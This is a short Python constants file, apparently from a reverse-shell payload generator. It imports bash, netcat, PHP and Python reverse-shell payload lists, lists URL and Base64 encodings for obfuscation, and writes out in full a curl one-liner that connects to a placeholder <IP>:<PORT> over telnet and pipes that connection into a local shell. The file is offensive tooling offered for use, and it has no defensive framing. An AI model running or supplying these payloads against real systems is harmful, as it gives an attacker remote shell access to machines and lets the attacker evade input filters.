from constants.rev_shell_payloads.bash_rev_shells import bash_payloads
from constants.rev_shell_payloads.nc_rev_shells import nc_payloads
from constants.rev_shell_payloads.php_rev_shells import php_payloads
from constants.rev_shell_payloads.python_rev_shells import python_payloads

ENCODINGS = ["URL", "Double URL", "Base64+URL", "Base64+Double URL"]

LINUX_SHELLS = [
    "sh",
    "/bin/sh",
    "bash",
    "/bin/bash",
    "zsh"
]

PAYLOADS = {
    "win": {

    },
    "lin": {
        "bash": bash_payloads,
        "nc": nc_payloads,
        "curl": [
            ("curl", "C='curl -Ns telnet://<IP>:<PORT>'; $C </dev/null 2>&1 | <SHELL> 2>&1 | $C >/dev/null"),
        ],
        "php": php_payloads,
        "python": python_payloads,
    }
}

